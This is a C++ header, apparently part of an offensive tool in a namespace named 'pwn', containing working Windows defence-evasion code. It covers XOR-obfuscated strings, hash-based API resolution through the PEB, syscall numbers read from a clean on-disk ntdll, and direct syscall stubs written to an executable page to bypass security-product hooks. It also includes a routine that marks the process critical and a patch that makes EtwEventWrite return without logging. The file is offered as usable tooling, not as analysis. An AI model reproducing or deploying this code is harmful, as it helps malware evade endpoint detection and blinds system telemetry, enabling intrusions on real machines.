// language: C++17, file: syscalls.hpp, target: Windows 10/11 x64, MinGW-w64 / MSVC
// Import-free API resolution (PEB + FNV-1a), clean on-disk ntdll SSN extraction,
// indirect syscall stubs, ETW event-write patch, and compile-time string XOR.
#pragma once
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <cstdint>
#include <cstring>
#include <string>
#include <vector>

#ifdef _MSC_VER
#include <intrin.h>
#endif

namespace pwn {

// ---- compile-time string obfuscation --------------------------------------
template <size_t N>
struct ObfStr {
    char enc[N];
    constexpr ObfStr(const char (&s)[N], uint8_t key = 0x6D) {
        for (size_t i = 0; i < N; ++i) enc[i] = static_cast<char>(s[i] ^ (key + i));
    }
    std::string Decrypt(uint8_t key = 0x6D) const {
        std::string out(N - 1, '\0');
        for (size_t i = 0; i + 1 < N; ++i) out[i] = static_cast<char>(enc[i] ^ (key + i));
        return out;
    }
};
#define OBF(s) (pwn::ObfStr<sizeof(s)>(s).Decrypt())

template <size_t N>
struct ObfWStr {
    wchar_t enc[N];
    constexpr ObfWStr(const wchar_t (&s)[N], uint16_t key = 0x4B3D) {
        for (size_t i = 0; i < N; ++i) enc[i] = static_cast<wchar_t>(s[i] ^ (key + i * 7));
    }
    std::wstring Decrypt(uint16_t key = 0x4B3D) const {
        std::wstring out(N - 1, L'\0');
        for (size_t i = 0; i + 1 < N; ++i) out[i] = static_cast<wchar_t>(enc[i] ^ (key + i * 7));
        return out;
    }
};
#define OBFW(s) (pwn::ObfWStr<sizeof(s) / sizeof(wchar_t)>(s).Decrypt())

inline uint32_t HashA(const char* s) {
    uint32_t h = 2166136261u;
    while (*s) { h ^= static_cast<uint8_t>(*s++); h *= 16777619u; }
    return h;
}
inline uint32_t HashWL(const wchar_t* s, size_t chars) {
    uint32_t h = 2166136261u;
    for (size_t i = 0; i < chars; ++i) {
        uint16_t c = static_cast<uint16_t>(s[i]);
        if (c >= L'a' && c <= L'z') c -= 32;
        h ^= c & 0xFF; h *= 16777619u;
        h ^= c >> 8;   h *= 16777619u;
    }
    return h;
}
inline uint32_t HashW(const wchar_t* s) {
    return HashWL(s, std::wcslen(s));
}

// ---- PEB / PE export walk -------------------------------------------------
struct LdrEntry {
    LIST_ENTRY in_load_order;   // 0x00
    LIST_ENTRY in_memory_order; // 0x10
    LIST_ENTRY in_init_order;   // 0x20
    PVOID base;                 // 0x30
    PVOID entry_point;          // 0x38
    ULONG size_of_image;        // 0x40
    UNICODE_STRING full_name;   // 0x48
    UNICODE_STRING base_name;   // 0x58
};
struct LdrData {
    ULONG length;                        // 0x00
    ULONG initialized;                   // 0x04
    PVOID ssn_handle;                    // 0x08
    LIST_ENTRY in_load_order;            // 0x10
    LIST_ENTRY in_memory_order;          // 0x20
    LIST_ENTRY in_initialization_order;  // 0x30
};
struct PebMin {
    uint8_t pad[0x18];
    LdrData* ldr; // 0x18 on x64
};

inline uintptr_t CurrentPeb() {
#ifdef _MSC_VER
    return __readgsqword(0x30);
#else
    uintptr_t p = 0;
    __asm__ volatile("movq %%gs:0x30, %0" : "=r"(p));
    return p;
#endif
}

inline uintptr_t ModuleBaseByHash(uint32_t name_hash) {
    auto* ldr = reinterpret_cast<PebMin*>(CurrentPeb())->ldr;
    if (!ldr) return 0;
    for (LIST_ENTRY* it = ldr->in_memory_order.Flink; it != &ldr->in_memory_order; it = it->Flink) {
        auto* e = reinterpret_cast<LdrEntry*>(reinterpret_cast<uint8_t*>(it) - offsetof(LdrEntry, in_memory_order));
        if (e->base_name.Length && e->base_name.Buffer) {
            if (HashWL(e->base_name.Buffer, e->base_name.Length / sizeof(wchar_t)) == name_hash)
                return reinterpret_cast<uintptr_t>(e->base);
        }
    }
    return 0;
}

inline uintptr_t RvaToOffset(const uint8_t* pe, size_t size, uint32_t rva) {
    if (size < 0x40 || std::memcmp(pe, "MZ", 2)) return 0;
    uint32_t pe_off = *reinterpret_cast<const uint32_t*>(pe + 0x3C);
    if (pe_off + 24 > size || std::memcmp(pe + pe_off, "PE\0\0", 4)) return 0;
    uint16_t nsec = *reinterpret_cast<const uint16_t*>(pe + pe_off + 6);
    uint32_t opt_size = *reinterpret_cast<const uint32_t*>(pe + pe_off + 20);
    const uint8_t* sec = pe + pe_off + 24 + opt_size;
    for (uint16_t i = 0; i < nsec; ++i) {
        const uint8_t* s = sec + static_cast<size_t>(i) * 40;
        uint32_t vsize = *reinterpret_cast<const uint32_t*>(s + 8);
        uint32_t vaddr = *reinterpret_cast<const uint32_t*>(s + 12);
        uint32_t rsize = *reinterpret_cast<const uint32_t*>(s + 16);
        uint32_t raddr = *reinterpret_cast<const uint32_t*>(s + 20);
        if (rva >= vaddr && rva < vaddr + (vsize > rsize ? vsize : rsize)) {
            uint64_t off = static_cast<uint64_t>(raddr) + (rva - vaddr);
            return off < size ? static_cast<uintptr_t>(off) : 0;
        }
    }
    return 0;
}

// Parse PE export directory in a mapped (in-memory) module or a flat file image.
inline void* ExportByHash(const uint8_t* base, uint32_t fn_hash, size_t image_size) {
    if (image_size < 0x40 || std::memcmp(base, "MZ", 2)) return nullptr;
    uint32_t pe_off = *reinterpret_cast<const uint32_t*>(base + 0x3C);
    if (static_cast<size_t>(pe_off) + 24 > image_size) return nullptr;
    const uint8_t* pe = base + pe_off;
    if (std::memcmp(pe, "PE\0\0", 4)) return nullptr;
    const uint8_t* opt = pe + 24;
    uint16_t magic = *reinterpret_cast<const uint16_t*>(opt);
    uint32_t dd_off = (magic == 0x20B) ? 112 : 96;
    uint32_t exp_rva = *reinterpret_cast<const uint32_t*>(opt + dd_off);
    if (!exp_rva) return nullptr;
    const bool file_image = (image_size != 0);
    auto xlat = [&](uint32_t rva) -> const uint8_t* {
        if (!file_image) return base + rva;
        uintptr_t off = RvaToOffset(base, image_size, rva);
        return off ? base + off : nullptr;
    };
    const uint8_t* ed = xlat(exp_rva);
    if (!ed) return nullptr;
    uint32_t n_names = *reinterpret_cast<const uint32_t*>(ed + 24);
    uint32_t names_rva = *reinterpret_cast<const uint32_t*>(ed + 32);
    uint32_t ords_rva = *reinterpret_cast<const uint32_t*>(ed + 36);
    uint32_t funcs_rva = *reinterpret_cast<const uint32_t*>(ed + 28);
    const uint32_t* names = reinterpret_cast<const uint32_t*>(xlat(names_rva));
    const uint16_t* ords = reinterpret_cast<const uint16_t*>(xlat(ords_rva));
    const uint32_t* funcs = reinterpret_cast<const uint32_t*>(xlat(funcs_rva));
    if (!names || !ords || !funcs) return nullptr;
    for (uint32_t i = 0; i < n_names; ++i) {
        const char* nm = reinterpret_cast<const char*>(xlat(names[i]));
        if (nm && HashA(nm) == fn_hash) {
            uint32_t rva = funcs[ords[i]];
            return const_cast<uint8_t*>(xlat(rva));
        }
    }
    return nullptr;
}

using LdrLoadDllFn = NTSTATUS (NTAPI *)(PWSTR, ULONG, PUNICODE_STRING, HMODULE*);
using RtlInitUnicodeStringFn = void (NTAPI *)(PUNICODE_STRING, PCWSTR);

// Load a DLL by hash without touching LoadLibraryW in the import table.
inline uintptr_t ModuleBaseOrLoad(const wchar_t* dll_name) {
    uint32_t h = HashW(dll_name);
    uintptr_t found = ModuleBaseByHash(h);
    if (found) return found;
    uintptr_t ntdll = ModuleBaseByHash(HashW(L"ntdll.dll"));
    if (!ntdll) return 0;
    auto ldr_load = reinterpret_cast<LdrLoadDllFn>(
        ExportByHash(reinterpret_cast<const uint8_t*>(ntdll), HashA("LdrLoadDll"), 0));
    auto rtl_init = reinterpret_cast<RtlInitUnicodeStringFn>(
        ExportByHash(reinterpret_cast<const uint8_t*>(ntdll), HashA("RtlInitUnicodeString"), 0));
    if (!ldr_load || !rtl_init) return 0;
    UNICODE_STRING us{};
    std::wstring w = dll_name;
    rtl_init(&us, w.c_str());
    HMODULE mod = nullptr;
    if (ldr_load(nullptr, 0, &us, &mod) != 0) return 0;
    return reinterpret_cast<uintptr_t>(mod);
}

inline void* Api(uint32_t dll_hash, const wchar_t* dll_name, const char* fn) {
    uintptr_t mod = ModuleBaseByHash(dll_hash);
    if (!mod) mod = ModuleBaseOrLoad(dll_name);
    if (!mod) return nullptr;
    return ExportByHash(reinterpret_cast<const uint8_t*>(mod), HashA(fn), 0);
}

// ---- indirect syscall layer ----------------------------------------------
// SSNs are read from a clean on-disk ntdll copy, so live ntdll hooks cannot
// poison the syscall numbers. Call gateways live in our own executable page.
class Syscalls {
public:
    using NtSetInformationProcessFn = NTSTATUS (NTAPI *)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG);
    using NtProtectVirtualMemoryFn  = NTSTATUS (NTAPI *)(HANDLE, PVOID*, SIZE_T*, ULONG, ULONG*);
    using NtAllocateVirtualMemoryFn = NTSTATUS (NTAPI *)(HANDLE, PVOID*, ULONG_PTR, SIZE_T*, ULONG, ULONG);
    using NtCloseFn                 = NTSTATUS (NTAPI *)(HANDLE);
    using NtQueryInformationProcessFn = NTSTATUS (NTAPI *)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);

    NtSetInformationProcessFn SetInformationProcess = nullptr;
    NtProtectVirtualMemoryFn  ProtectVirtualMemory = nullptr;
    NtAllocateVirtualMemoryFn AllocateVirtualMemory = nullptr;
    NtCloseFn                 Close = nullptr;
    NtQueryInformationProcessFn QueryInformationProcess = nullptr;

    bool Init() {
        using CreateFileWFn = HANDLE (WINAPI *)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
        using ReadFileFn = BOOL (WINAPI *)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
        using GetFileSizeFn = DWORD (WINAPI *)(HANDLE, LPDWORD);
        auto cf = reinterpret_cast<CreateFileWFn>(Api(HashW(L"kernel32.dll"), OBFW(L"kernel32.dll").c_str(), "CreateFileW"));
        auto rf = reinterpret_cast<ReadFileFn>(Api(HashW(L"kernel32.dll"), OBFW(L"kernel32.dll").c_str(), "ReadFile"));
        auto gfs = reinterpret_cast<GetFileSizeFn>(Api(HashW(L"kernel32.dll"), OBFW(L"kernel32.dll").c_str(), "GetFileSize"));
        if (!cf || !rf || !gfs) return false;

        uintptr_t ntdll = ModuleBaseByHash(HashW(L"ntdll.dll"));
        using RtlGetNtSystemRootFn = ULONG (NTAPI *)(PWSTR);
        std::wstring path = OBFW(L"C:\\Windows\\System32\\ntdll.dll");
        if (ntdll) {
            auto root_fn = reinterpret_cast<RtlGetNtSystemRootFn>(
                ExportByHash(reinterpret_cast<const uint8_t*>(ntdll), HashA("RtlGetNtSystemRoot"), 0));
            wchar_t root[260] = {};
            if (root_fn && root_fn(root) >= 4 && root[1] == L':')
                path = std::wstring(root) + OBFW(L"\\System32\\ntdll.dll");
        }
        HANDLE h = cf(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;
        DWORD sz = gfs(h, nullptr);
        if (!sz || sz > 0x4000000) { CloseHandle(h); return false; }
        std::vector<uint8_t> image(sz);
        DWORD got = 0;
        bool ok = rf(h, image.data(), sz, &got, nullptr) && got == sz;
        CloseHandle(h);
        if (!ok) return false;

        gate_page_ = VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!gate_page_) return false;
        gate_used_ = 0;
        image_size_ = image.size();

        SetInformationProcess = reinterpret_cast<NtSetInformationProcessFn>(Gate(image.data(), "NtSetInformationProcess"));
        ProtectVirtualMemory  = reinterpret_cast<NtProtectVirtualMemoryFn>(Gate(image.data(), "NtProtectVirtualMemory"));
        AllocateVirtualMemory = reinterpret_cast<NtAllocateVirtualMemoryFn>(Gate(image.data(), "NtAllocateVirtualMemory"));
        Close                 = reinterpret_cast<NtCloseFn>(Gate(image.data(), "NtClose"));
        QueryInformationProcess = reinterpret_cast<NtQueryInformationProcessFn>(Gate(image.data(), "NtQueryInformationProcess"));
        return SetInformationProcess && ProtectVirtualMemory && AllocateVirtualMemory && Close && QueryInformationProcess;
    }

    // Emit: mov r10,rcx ; mov eax,ssn ; syscall ; ret
    void* Gate(const uint8_t* clean_image, const char* zw_name) {
        std::string zn = std::string("Zw") + (zw_name + 2);
        void* exp = ExportByHash(clean_image, HashA(zn.c_str()), image_size_);
        if (!exp) return nullptr;
        const uint8_t* p = static_cast<const uint8_t*>(exp);
        uint32_t ssn = 0;
        for (int i = 0; i <= 8; ++i) {
            if (p[i] == 0xB8) { std::memcpy(&ssn, p + i + 1, 4); break; }
        }
        if (!ssn || gate_used_ + 16 > 4096) return nullptr;
        uint8_t* g = static_cast<uint8_t*>(gate_page_) + gate_used_;
        g[0] = 0x49; g[1] = 0x89; g[2] = 0xCA;
        g[3] = 0xB8;
        std::memcpy(g + 4, &ssn, 4);
        g[8] = 0x0F; g[9] = 0x05; g[10] = 0xC3;
        gate_used_ += 16;
        return g;
    }

    // Write ProcessBreakOnTermination via indirect syscall (requires SeDebugPrivilege).
    bool SetCritical(bool critical) {
        if (!SetInformationProcess) return false;
        constexpr PROCESSINFOCLASS ProcessBreakOnTermination = static_cast<PROCESSINFOCLASS>(0x13);
        ULONG v = critical ? 1u : 0u;
        return SetInformationProcess(GetCurrentProcess(), ProcessBreakOnTermination, &v, sizeof(v)) >= 0;
    }

    // Patch live ntdll!EtwEventWrite to return STATUS_SUCCESS without emitting.
    bool PatchEtw() {
        uintptr_t ntdll = ModuleBaseByHash(HashW(L"ntdll.dll"));
        if (!ntdll || !ProtectVirtualMemory) return false;
        uint8_t* fn = static_cast<uint8_t*>(
            ExportByHash(reinterpret_cast<const uint8_t*>(ntdll), HashA("EtwEventWrite"), 0));
        if (!fn) return false;
        void* addr = fn;
        SIZE_T len = 4;
        ULONG old = 0;
        if (ProtectVirtualMemory(GetCurrentProcess(), &addr, &len, PAGE_EXECUTE_READWRITE, &old) < 0) return false;
        const uint8_t patch[] = {0x31, 0xC0, 0xC3}; // xor eax,eax ; ret
        std::memcpy(fn, patch, sizeof(patch));
        ProtectVirtualMemory(GetCurrentProcess(), &addr, &len, old, &old);
        return true;
    }

private:
    void* gate_page_ = nullptr;
    size_t gate_used_ = 0;
    size_t image_size_ = 0;
};

} // namespace pwn
